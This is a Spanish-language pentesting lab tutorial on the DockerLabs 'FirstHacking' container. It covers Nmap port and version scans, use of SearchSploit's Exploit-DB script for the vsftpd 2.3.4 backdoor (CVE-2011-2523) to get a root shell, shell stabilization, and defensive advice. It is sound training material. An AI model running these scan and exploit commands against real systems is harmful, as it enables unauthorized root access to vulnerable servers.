# Metodología de Reconocimiento y Explotación de Servicios Vulnerables con Nmap y SearchSploit

- **Área temática:** Desarrollo seguro, auditoría y pentesting
- **Fecha de referencia:** 2026-09-25
- **Conceptos y herramientas clave:** DockerLabs, contenedores Docker, pentesting, reconocimiento y enumeración, Nmap (`-sS`, `-sC`, `-sV`, `-Pn`, `--min-rate`), TCP three-way handshake, TTL, vsftpd 2.3.4, CVE-2011-2523, puerta trasera (backdoor), Exploit-DB, SearchSploit, estabilización de shell interactiva (`script`, `TERM=xterm`), aislamiento de red NAT frente a adaptador puente.
- **Práctica relacionada:** [ExplotacionServicios](../../../ExplotacionServicios/)

## Síntesis conceptual

Una prueba de penetración (*pentesting*) sobre infraestructura de red sigue una metodología sistemática y verificable que parte de información mínima (habitualmente una sola dirección IP objetivo) y progresa a través de cinco etapas técnicas: descubrimiento de puertos abiertos, enumeración detallada de servicios y versiones, investigación de vulnerabilidades públicas catalogadas bajo el estándar CVE, explotación controlada y demostración documentada del acceso obtenido. Ejecutar cada fase de forma manual desde la terminal, prescindiendo en etapas formativas de marcos de explotación totalmente automatizados, permite comprender el comportamiento real de los protocolos de red y el mecanismo exacto por el cual un servicio mal mantenido cede el control del sistema.

El empleo de laboratorios efímeros basados en contenedores vulnerables (como DockerLabs y su escenario *FirstHacking*) permite reproducir en un entorno aislado fallos críticos históricos, ejemplificados en la puerta trasera de **vsftpd 2.3.4 (`CVE-2011-2523`)**. Este caso evidencia cómo la permanencia de una sola versión de software desactualizada expuesta en red habilita la ejecución remota de comandos directamente como superusuario (`root`), reforzando la obligatoriedad de la gestión continua de parches, el cierre de puertos innecesarios y las auditorías técnicas exigidas por normas como ISO/IEC 27001, ISO/IEC 27002 e ISO 31000.

## Desarrollo técnico

### 1. Despliegue aislado del laboratorio sobre contenedores Docker

En plataformas de entrenamiento como **DockerLabs**, cada objetivo ("máquina") se distribuye como una imagen empaquetada de **Docker** acompañada de un script automatizado en Bash (`auto_deploy.sh`). A diferencia de levantar una segunda máquina virtual completa, el contenedor comparte el kernel de Kali Linux aislando sus procesos y su pila de red interna (por ejemplo, en el segmento `172.17.0.0/16`), y se destruye limpiamente al finalizar la sesión con `Ctrl+C`.

```bash
cd ~/Downloads                             # Ubicarse en el directorio de descarga del paquete
file firsthacking.zip                      # Confirmar que el archivo descargado corresponde a un comprimido ZIP
unzip firsthacking.zip                     # Extraer la imagen (.tar) y el script de despliegue (auto_deploy.sh)
ls -l auto_deploy.sh                       # Verificar propietario ('kali') y ausencia inicial del bit de ejecución
chmod 755 auto_deploy.sh                   # Otorgar permisos rwxr-xr-x (equivalente rápido: chmod +x auto_deploy.sh)
sudo ./auto_deploy.sh firsthacking.tar     # Elevar puntualmente el proceso para instalar/iniciar Docker y desplegar el host
```

Aspectos técnicos clave durante la puesta en marcha del contenedor:

- **Propiedad y permisos en Linux:** únicamente el usuario propietario del archivo o `root` pueden modificar sus modos con `chmod`. Además, invocar `sudo <comando>` eleva exclusivamente ese proceso puntual (necesario para gestionar el servicio `docker.io` mediante `apt` y crear interfaces virtuales) sin convertir toda la sesión interactiva en `root`.
- **Integridad de configuraciones y arquitectura de CPU:** si `apt` instala `docker.io` por primera vez y consulta sobre la purga o reemplazo de configuraciones previas de Kali Linux, se debe conservar la configuración existente del sistema y asegurar que no exista otro proceso `apt upgrade` reteniendo el bloqueo de paquetes. En equipos anfitriones con procesadores **ARM64** (como arquitecturas Apple Silicon), desplegar contenedores compilados para `x86_64`/`amd64` requiere habilitar emulación binaria multiarquitectura (`binfmt`/QEMU) en Docker para que el contenedor inicie y asigne su dirección IP (por ejemplo, `172.17.0.2`).

### 2. Fase de reconocimiento y enumeración activa con Nmap

Contando únicamente con la dirección IP del objetivo (`172.17.0.2`), se abre una nueva pestaña de terminal (`Ctrl+Shift+T`) y se eleva la sesión (`sudo su`), ya que la inyección y lectura de paquetes crudos (*raw packets*) requiere privilegios administrativos. La documentación técnica completa de la herramienta puede consultarse localmente mediante `man nmap` (paginada con `less`, buscando banderas con `/texto`, saltando a la siguiente coincidencia con `n`, a la anterior con `N` y saliendo con `q`).

#### Primer escaneo: descubrimiento exhaustivo de puertos abiertos

En una conexión TCP normal se completa el saludo de tres vías (**three-way handshake**: el cliente envía `SYN`, el servidor responde `SYN/ACK` y el cliente confirma con `ACK`). El escaneo **TCP SYN (`-sS`)**, denominado *escaneo medio abierto*, envía el paquete `SYN`, interpreta el `SYN/ACK` como puerto abierto (o `RST` como cerrado) e interrumpe la negociación sin enviar el `ACK` final, logrando mayor rapidez y menor huella en registros de aplicación.

```bash
# Fase 1: barrido rápido de los 65 535 puertos TCP sobre el contenedor objetivo
nmap -sS -Pn -n -vvv -p- --min-rate 5000 -oN primer_escaneo 172.17.0.2
```

El orden de las banderas en **Nmap** no altera su ejecución; cada parámetro cumple una función precisa en la fase de enumeración:

| Parámetro | Nombre / Mecanismo | Propósito técnico en la auditoría |
|---|---|---|
| `-sS` | *TCP SYN Stealth Scan* | Escaneo medio abierto sin completar el *three-way handshake*; ágil y menos ruidoso. |
| `-Pn` | *No Ping* (omitir descubrimiento ICMP) | Asume que el host está activo sin enviar eco ICMP previo, sorteando firewalls o sistemas que bloquean *ping* por defecto. |
| `-n` | Desactivar resolución DNS | Evita consultas inversas de nombres de dominio para acelerar el barrido y operar con direcciones IP puras. |
| `-vvv` | Máxima verbosidad (*triple verbose*) | Muestra en consola los hallazgos, puertos abiertos y eventos internos en el instante en que ocurren. |
| `-p-` | Rango completo de puertos | Escanea la totalidad de los **65 535 puertos** TCP (`1-65535`), evitando omitir servicios ocultos en puertos no estándar. |
| `--min-rate 5000` | Tasa mínima de paquetes/segundo | Fuerza el envío de al menos 5000 paquetes por segundo (uso exclusivo en laboratorios locales controlados). |
| `-oN <archivo>` | *Normal Output* | Guarda el reporte legible en texto plano para consulta posterior sin depender del historial visual de la consola. |
| `-sC` | *Default NSE Scripts* | Ejecuta el conjunto predeterminado de scripts de reconocimiento del motor *Nmap Scripting Engine*. |
| `-sV` | *Service/Version Detection* | Inspecciona banners y respuestas del protocolo para identificar el software exacto y su versión en cada puerto abierto. |

#### Segundo escaneo: identificación precisa de servicio y versión

Una vez que el primer barrido revela únicamente el puerto **`21/tcp` (FTP)** abierto, se ejecuta un escaneo quirúrgico dirigido solo a ese puerto para extraer versión y metadatos:

```bash
# Fase 2: enumeración profunda de versión y scripts NSE únicamente sobre el puerto detectado
nmap -p 21 -sC -sV -Pn -n -vvv --min-rate 5000 -oN segundo_escaneo 172.17.0.2
```

El reporte arroja `21/tcp open ftp syn-ack ttl 64 vsftpd 2.3.4` y sistema operativo `Unix`. Además del nombre y versión exacta del demonio FTP (*Very Secure FTP Daemon* `2.3.4`), el valor **TTL (*Time to Live*)** cercano a `64` indica el contador de saltos de red restantes del paquete IP, característico de sistemas Linux/Unix conectados directamente sin enrutadores intermedios adicionales.

### 3. Investigación de vulnerabilidades (CVE) y explotación con SearchSploit

Al contrastar la versión detectada (`vsftpd 2.3.4`) frente a las ramas actuales mantenidas en repositorios de distribuciones como Debian (`3.0.x`), la investigación técnica confirma que el paquete fuente de la versión `2.3.4` distribuido históricamente contenía una **puerta trasera (*backdoor*)** registrada bajo el identificador estándar **CVE-2011-2523** (*Backdoor Command Execution*). Técnicamente, una puerta trasera es un mecanismo oculto en un servicio o binario que abre un canal subrepticio de acceso remoto sin pasar por los controles legítimos de autenticación.

Aunque existen módulos automatizados en marcos como *Metasploit Framework* (Rapid7), desde una perspectiva de ingeniería y aprendizaje resulta preferible localizar e inspeccionar el *exploit* independiente empleando **SearchSploit**, la interfaz de consola en Kali Linux para la base local de **Exploit-DB** (`/usr/share/exploitdb`):

```bash
searchsploit vsftpd 2.3.4                  # Buscar exploits locales asociados al servicio y versión exacta
searchsploit -m unix/remote/49757.py       # Copiar (-m, mirror) el script en Python al directorio de trabajo actual
python3 49757.py -h                        # Revisar modo de uso y parámetros requeridos por el exploit
python3 49757.py 172.17.0.2                # Lanzar el exploit contra la dirección IP del contenedor
```

Al ejecutar el script por primera vez puede presentarse un error de conexión rechazada o tiempo de espera mientras el servicio FTP activa el puerto secundario de la puerta trasera; al repetir el comando inmediatamente se obtiene la confirmación `Success, shell opened`, otorgando ejecución directa de comandos dentro del objetivo.

### 4. Estabilización de shell interactiva y demostración de la intrusión

La consola inicial devuelta por el *exploit* es una *shell* básica no interactiva: carece de indicador de usuario/ruta (*prompt*), tiene la variable de terminal definida como `dumb` (o sin definir) e impide ejecutar utilidades visuales como `clear` (`TERM environment variable not set`). Para transformarla en una pseudoterminal (**PTY**) funcional en Bash se aplica el siguiente tratamiento:

```bash
# 1. Invocar una sesión interactiva de /bin/bash mediante 'script' descartando registros en /dev/null:
script /dev/null -c /bin/bash

# 2. Inspeccionar y corregir la variable de entorno TERM en la sesión actual para habilitar limpieza y control:
echo $TERM
export TERM=xterm
clear
```

Para documentar técnicamente que la explotación fue exitosa y que los comandos se están ejecutando dentro del activo vulnerado y no en la máquina auditora, se contrastan la identidad, el nombre de host y el direccionamiento IP entre ambas terminales:

```bash
# Evidencia ejecutada DENTRO del contenedor comprometido:
pwd             # Muestra el directorio del servicio vulnerable (/vsftpd-2.3.4)
whoami          # Retorna 'root' (compromiso total con máximos privilegios)
hostname        # Retorna el identificador único del contenedor (ej. 9aab6f089fc6)
hostname -I     # Muestra únicamente las direcciones IP asignadas al contenedor (ej. 172.17.0.2)

# Contraste ejecutado en una terminal LOCAL de Kali Linux:
whoami          # Retorna 'kali' (o sesión local del auditor)
hostname        # Retorna 'kali'
hostname -I     # Muestra la IP de la máquina virtual auditora en otra subred (ej. 10.0.2.15)
```

### 5. Aislamiento de red en laboratorios: NAT frente a Adaptador Puente

Al operar máquinas virtuales de auditoría o levantar servicios deliberadamente vulnerables, la configuración del adaptador de red en el hipervisor (VirtualBox o VMware) determina el nivel de exposición frente al entorno real:

| Modo de red virtual | Funcionamiento técnico | Impacto de seguridad en laboratorios |
|---|---|---|
| **Red NAT (*Network Address Translation*)** | Crea una red privada interna detrás del hipervisor (ej. `10.0.2.0/24`); la máquina virtual sale a internet a través del anfitrión pero permanece invisible desde el exterior. | **Configuración recomendada:** aísla tanto a Kali Linux como a los contenedores vulnerables respecto de otros equipos conectados a la red doméstica o corporativa. |
| **Adaptador Puente (*Bridged Adapter*)** | Conecta la interfaz virtual directamente al router físico local (Wi-Fi o Ethernet), asignándole una IP del mismo segmento LAN que el computador anfitrión. | **Riesgo elevado con máquinas vulnerables:** cualquier dispositivo conectado a la misma red local puede escanear y explotar las puertas traseras activas del laboratorio. |

## Criterios prácticos y controles defensivos

- **Gestión rigurosa de actualizaciones y ciclo de vida de software:** auditar versiones en producción y aplicar parches de seguridad de forma oportuna; mantener servicios obsoletos con CVE públicos (como `vsftpd 2.3.4`) equivale a dejar acceso `root` abierto en la red.
- **Sustitución de protocolos inseguros y reducción de superficie:** desactivar servicios FTP legados en el puerto `21` cuando no sean indispensables y migrar transferencias de archivos hacia protocolos cifrados y autenticados como **SFTP** o **FTPS**.
- **Prudencia con tasas agresivas de escaneo en entornos reales:** evitar banderas como `--min-rate 5000` durante auditorías sobre infraestructura productiva, ya que el envío masivo de paquetes por segundo puede degradar servicios frágiles, saturar enlaces o disparar bloqueos automáticos en IPS/firewalls.
- **Comprensión manual y revisión de código antes de ejecutar exploits:** priorizar el análisis manual sobre herramientas automatizadas como Metasploit al diagnosticar fallos, y leer siempre el código fuente de cualquier script obtenido en Exploit-DB antes de lanzarlo.
- **Confinamiento estricto de entornos vulnerables:** ejecutar contenedores de práctica exclusivamente sobre adaptadores virtuales en modo NAT o red interna aislada, destruyendo el contenedor al concluir las pruebas.
